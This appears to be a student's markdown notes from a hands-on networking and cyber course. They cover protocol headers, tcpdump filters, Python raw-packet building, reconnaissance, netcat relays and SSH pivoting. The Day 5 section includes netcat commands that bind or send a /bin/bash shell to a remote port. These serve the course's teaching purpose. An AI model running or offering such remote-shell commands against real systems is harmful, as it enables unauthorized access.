# All Headers  
## https://github.com/pmurphyhoff/notestime/wiki/Networking-Headers  
# Useful links  
> Activity CTFd: http://10.50.20.75:8000/  
> Practice CTFd: http://10.50.22.14:8000/  
> FG: https://net.cybbh.io/public/networking/latest/index.html  
> WhiteBoard: https://miro.com/app/board/o9J_klSqCSY=/  
> https://www.ieee.org/  
> https://www.ietf.org/  
> https://www.iana.org/  
> https://www.rfc-editor.org/rfc/rfc(#)  
> https://docs.python.org/3/library/socket.html  
# Day 1  
## morning  
### networking fundamentals  
> binary, hex and base64  
> message formatting - data, encapsulated with headers, goes from layer to layer  
> know what headers look like to watch for injection  
> Application -> Presentation -> Session -> Transport -> Network -> Data Link -> Physical  
### Physical  
> hardware specs, encoding and signaling, data transmission and reception, physical network design, data (1s and 0s)  
### Data Link  
> sublayered into MAC (Media Access Control) and LLC (Logical Link Control)  
> Ethernet Header = 7 byte preamble, 1 byte SFD, Frame (64-1518 bytes)  
> Frame = MAC Header, Data, CRC/FCS  
> MAC Header 14 bytes = Dest MAC, Source MAC, Ethertype byte 12-13  
> Data 46-1500 bytes = Payload  
> CRC/FCS 4 bytes  
> Ethertypes = 0800, 0806, 86DD, 8100 (IPv4, ARP, IPv6, VLAN)  
> ARP = 2 byte hardware type, 2 byte protocol type, 1 byte hardware address, 1 byte protocol address, 2 bytes operation, 6 byte sender hardware address, 4 byte sender protocol address, 6 byte target hardware address, 4 byte target protocol address  
> ARP = layer 2 to 3, MAC to IP and vice versa  
### Network  
> IPv4 header = version 4 bits, IHL 4 bits, DSCP 6 bits, ECN 2 bits, Total Length 2 bytes, identification 2 bytes, flags 3 bits (evil bit = 0, don't fragment, more fragments), fragment offset 13 bits, TTL 1 byte, protocol 1 byte, header checksum 2 bytes, source/dest IP 4 bytes, options 4 bytes (not really used)  
> fragmentation = MTU sizes are different, reserved bit = 0, don't fragment can be 0 or 1 to indicate whether it is going to be fragmented, more fragments indicates whether it is the last fragment or if there are more  
> IPv6 header = version 4 bits, traffic class 1 byte, flow label 20 bits, payload length 2 bytes, next header 1 byte, hop limit 1 byte, source/dest ipv6 16 bytes  
> fingerprinting = chosen values for TTL, MTUs, and other identifiers can help identify OS and architecture  
> ICMP header = type 1 byte, code 1 byte, checksum 2 bytes, message variable length  
> APIPA and SLAAC for IPv4 and IPv6  
## afternoon  
### SCAPY  
# Day 2  
## morning  
### Transport  
> TCP header = source port 2 bytes, dest port 2 bytes, 4 byte sequence number, 4 byte acknowledgement number, 4 bit offset, 4 bit reserved, 1 byte tcp flags, 2 byte window, 2 byte checksum, 2 byte urgent pointer, 4 byte tcp options  
> Flags = C, E, U, A, P, R, S, F  
> Congestion Window Reduced, ECN Echo, Urgent, Ack, Push, Reset, Syn, Fin  
> UDP header = source port 2 byte, dest port 2 byte, length 2 byte, checksum 2 byte  
### Session  
> SOCKS 4/5 = TCP 1080, Client/Server, 16 byte Ethernet Header, 20-40 byte IPv4/6 Header, 20-60 byte TCP Header, Variable Length Message and Data, 4 byte Ethernet Trailer  
> BIOS/SMB = TCP 139/445 and UDP 137/138, NetBIOS, Datagram UDP 138, Session TCP 139, same Ethernet and IP Headers, TCP or UDP Header, variable NetBIOS service, SMB Protocol, and Data fields, same Trailer  
> PPTP = TCP 1723, 2 byte length, 2 byte message type, 4 byte magic cookie, 4 byte data  
> RPC = any port, request/response protocol, request data, receives, displays  
### Presentation  
> translation, formatting, encoding/encryption, compression  
### Application  
> FTP = TCP 20/21, Commands vs Replies, Active vs Passive, header same as SOCKS  
> ssh = TCP 22, client/server authentication, asymmetric for key exchange, symmetric for sessions, header same as FTP, uses User and Host public keys for identification, Session Key is created by client to secure session  
> Telnet = header same as FTP, awful  
> SMTP = TCP 25, Commands and Responses, same Header  
> TACACS = TCP 49, simple and extended  
> HTTP(S) = TCP 80/443, same header, methods (get/head/post/put), status codes  
> POP = TCP 110, same header, Commands, Replies, Capabilities  
> IMAP = TCP 143, same header, Commands, Status Response, Capabilities  
> RDP = TCP 3389, same header, Remote Desktop  
> DNS = TCP/UDP 53, queries and responses, zone transfers  
> DHCP = UDP 67/68, assigning IPs to hosts  
> TFTP = UDP 69, Opcodes, Error Codes, UDP header instead of TCP  
> NTP = UDP 123, network time protocol  
> SNMP = UDP 161/162, 7 message types (Get, Set, Get Next, Get Bulk, Response, Trap, Inform), header same as TFTP  
### Traffic Sniffing  
> NIC takes data off the wire, Kernel converts it to raw sockets, goes through a filter, sent to user space as PCAPS  
> Wireshark, TShark, TCPDump  
> sudo tcpdump -i eth0 'Filter' -XX -w writetofile.pcap -r readfrompcap -v verbose  
## afternoon  
### BPFs  
> sudo tcpdump {A} [B:C] {D} {E} {F} {G}  
> protocol, header offset, byte length, & bitwise mask, comparison operator, result, logical operator  
> protocol[byte offset] & 0x(bits to look at) = (bits to compare to)  
> ip[6] & 0x40 = 0x40 for no frag  
# Day 3  
## morning  
### Socket Types  
> 3 types, stream, datagram, raw  
> stream = connection oriented and sequenced, connection establishment and teardown, TCP, SCTP, Bluetooth  
> datagram = connectionless, quickly sending and receiving, UDP  
> raw = direct sending and receiving of IP packets, without protocol specific formatting  
### User vs Kernel  
> user = stream and datagram, most common, do not require privs  
> kernel = raw, access hardware on behalf of user application, requires privs  
### Programming  
> import socket, use s = socket.socket(socket.FAMILY,socket.TYPE,socket.PROTOCOL)  
> family = AF_INET, AF_INET6, AF_UNIX  
> type = SOCK_STREAM, SOCK_DGRAM, SOCK_RAW  
> proto = 0, IPPROTO_RAW  
### Raw Sockets  
> RFC 791  
> must build all headers from scratch  
## afternoon  
### packet building  
```
#stream  
#!/usr/bin/python3
import socket
s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
ipaddr = '127.0.0.1'
port = 54321 
s.connect((ipaddr, port))
s.send(b'Hello\n')#b = bytes-like
response, conn = s.recvfrom(1024)#recvfrom = power of 2
print(response.decode())#default utf-8
s.close()

#datagram  
#!/usr/bin/python3
import socket
s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
ipaddr = '127.0.0.1'
port = 54321
s.sendto(b'Hola\n', (ipaddr, port))
response, conn = s.recvfrom(1024)
print(response.decode())

#raw (no tcp)  
#!/usr/bin/python3
import socket
import sys#for system level
from struct import *
try:
    s = socket.socket(socket.AF_INET, socket.SOCK_RAW, socket.IPPROTO_RAW)
except socket.error as msg:
    print(msg)
    sys.exit()
packet = ''
src_ip = "10.1.0.1"
dst_ip = "10.3.0.2"
#ip header
ip_ver_ihl = 69#ver and ihl
ip_tos = 0#dscp and ecn
ip_len = 0#length
ip_id = 12345#ip identififcation
ip_frag = 0#no frag
ip_ttl = 64#ttl
ip_proto = 16#TCP=6 UDP=17
ip_check = 0#checksum
ip_srcadd = socket.inet_aton(src_ip)#convert string to 32 bit binary
ip_dstadd = socket.inet_aton(dst_ip)
ip_header = pack('!BBHHHBBH4s4s', ip_ver_ihl, ip_tos, ip_len, ip_id, ip_frag, ip_ttl, ip_proto, ip_check, ip_srcadd, ip_dstadd)
#message
message = b'no habla ingles'
#packet
packet = ip_header + message
s.sendto(packet, (dst_ip, 0))

#raw with tcp header  
#!/usr/bin/python3
import socket
import sys#for system level
import array#tcp checksum array
from struct import *
try:
    s = socket.socket(socket.AF_INET, socket.SOCK_RAW, socket.IPPROTO_RAW)
except socket.error as msg:
    print(msg)
    sys.exit()
packet = ''
src_ip = "10.1.0.1"
dst_ip = "10.3.0.2"
#ip header
ip_ver_ihl = 69#ver and ihl
ip_tos = 0#dscp and ecn
ip_len = 0#length
ip_id = 12345#ip identififcation
ip_frag = 0#no frag
ip_ttl = 64#ttl
ip_proto = 6#tcp
ip_check = 0#checksum
ip_srcadd = socket.inet_aton(src_ip)#convert string to 32 bit binary
ip_dstadd = socket.inet_aton(dst_ip)
ip_header = pack('!BBHHHBBH4s4s', ip_ver_ihl, ip_tos, ip_len, ip_id, ip_frag, ip_ttl, ip_proto, ip_check, ip_srcadd, ip_dstadd)
#tcp header
tcp_src = 54321#src port
tcp_dst = 7777#dst port
tcp_seq = 454#seq num
tcp_ack_seq = 0#ack seq num
tcp_data_off = 5#data offset
tcp_reserve = 0#3 reserve bits + ns flag
tcp_flags = 0#flags
tcp_win = 65535#max window
tcp_chk = 0#checksum
tcp_urg_ptr = 0#if urg flag set
tcp_off_res = (tcp_data_off << 4) + tcp_reserve
#set tcp flags
tcp_fin = 0
tcp_syn = 1
tcp_rst = 0
tcp_psh = 0
tcp_ack = 0
tcp_urg = 0
tcp_ece = 0
tcp_cwr = 0
tcp_flags = tcp_fin + (tcp_syn << 1) + (tcp_rst << 2) + (tcp_psh << 3) + (tcp_ack << 4) + (tcp_urg << 5) + (tcp_ece << 6) + (tcp_cwr <<7)
#tcp header
tcp_header = pack('!HHLLBBHHH', tcp_src, tcp_dst, tcp_seq, tcp_ack_seq, tcp_off_res, tcp_flags, tcp_win, tcp_chk, tcp_urg_ptr)
#user data
user_data = b'i took the WOOOOOCCKKKK to POLAND'
#pseudo header
src_address = socket.inet_aton(src_ip)
dst_address = socket.inet_aton(dst_ip)
reserved = 0
protocol = socket.IPPROTO_TCP
tcp_length = len(tcp_header) + len(user_data)
ps_header = pack('!4s4sBBH', src_address, dst_address, reserved, protocol, tcp_length)
ps_header = ps_header + tcp_header + user_data
#checksum
def checksum(data):
    if len(data) % 2 !=0:
        data +=b'\0'
    res = sum(array.array("H", data))
    res = (res >> 16) + (res & 0xffff)
    res += res >> 16
    return (~res) & 0xffff
tcp_chk = checksum(ps_header)
#repack tcp header with checksum(< not in network order)
tcp_header = pack('!HHLLBBH', tcp_src, tcp_dst, tcp_seq, tcp_ack_seq, tcp_off_res, tcp_flags, tcp_win) + pack('H', tcp_chk) + pack('H', tcp_urg_ptr)
#packet
packet = ip_header + tcp_header + user_data
s.sendto(packet, (dst_ip, 0))
```
# Day 4  
## morning  
### Network reconnaissance  
> Active vs Passive, Internal vs External  
### Passive Recon  
> gathering info with interaction, more time consuming, low risk  
> identify ips, domains, sites, content, vulnerabilities  
> tools = whois queries, job sites, phone numbers, google, OS fingerprinting  
> external network recon, done outside of network  
> DNS (RFC 3912), DIG, Zone Transfers, Host History, google searches, shodan  
> DNS record types = A, AAAA, NS, CNAME, PTR, MX, TXT, SOA, SRV, AXFR  
### Network Scanning  
> remote to local, vice versa, local to local, remote to remote  
> range of ips vs one target  
> single source scan vs distributed  
> nmap and netcat  
## afternoon  
# Day 5  
## morning  
### data transfer, movement and redirection  
> TFTP, FTP (active or passive), SFTP, SCP  
> TFTP, UDP, simple, unsafe, no terminal, bootp, fast  
> FTP, tcp 20/21, authentication, validation, insecure by default, has a filesystem  
> SFTP, tcp port 22, symmetric and asymmetric encryption, FTP thru ssh, interactive terminal  
> FTPS, tcp 443, SSL/TLS encryption, terminal  
> curl ftp://IP:PORT >  
> scp, tcp 22, noninteractive, secure  
> download = scp user@remoteIP:file /destination  
> upload = scp file user@remoteIP:/destination  
> scp -P PORT to use a different port  
> ssh user@remoteIP -L PORT:localhost:22 -NT to open tunnel  
> scp -P PORT user@localhost:file /destination  
### redirection  
> mknod PIPER p, makes a named pipe  
> can be referenced by more than one process, has an assigned location, persistent  
> Listener = nc -lp PORT <> file, Client = nc IP PORT <> file  
> nc -lp PORT > PIPE | nc -lp PORT < PIPE  
```
nc -lp PORT where you want file, nc -lp PORT > PIPE (nc IP PORT > PIPE) | nc IP PORT < PIPE  
receives from relay, listens (or connects) to original target port, connects/sends the file to the final destination
T1 is listening for file, T2 has the file and sends to T3 (or waits for a connection from T3), T3 listens for file from T2 (or connects to T2) and sends the file to the listener on T1
```
> nc -c /bin/bash IP PORT, /bin/bash | nc IP PORT  
> nc -lp PORT -vvv
> nc -lp PORT -e /bin/bash  
## afternoon  
### ssh    
> v1 and v2  
> authentication, encryption, integrity  
> remote terminal  
> ssh, rlogin, scp, sftp  
> port forwarding = ssh-conn protocol, tunneling thru ssh, insecure encryption  
### local port forwarding  
> binds to local machine  
> ssh -p PORT user@pivot -L localport:tgt:tgtport -NT  
> ssh -L localport:tgt:tgtport -p PORT user@pivot -NT  
```
#to go thru local port to create a tunnel  
ssh user@pivot -L 1111:tgt:22 -NT
ssh user@localhost -p 1111 -L 2222:tgt:80 -NT
``` 
### dynamic tunneling  
> proxychains = 9050, socks4 proxy, can use scripts, TCP based  
` ssh -D PORT -p PORT user@pivot -NT `  
> proxychains allows the use of multiple things at once  
```
ssh user@pivot -D 9050 -NT  
proxychains ./netscan.sh  
proxychains ssh user@tgt  
```
### remote port forwarding  
> binds to the remote machine  
> ssh -p PORT user@remote -R remoteport:tgt:tgt -NT  
> ssh -R remoteport:tgt:tgtport -p PORT user@remote -NT  
```
#user@remoteIP using their remote 1111 port, thru your 22 port  
ssh student@172.16.82.106 -R 1111:localhost:22 -NT  
#user@remoteIP using your 2222, going thru their 1111  
ssh student@172.16.82.106 -L 2222:localhost:1111 -NT  
```
### covert channel  
> capability to transfer info objects between endpoints  
> Tunnels, ICMP, DNS, HTTP(S)  
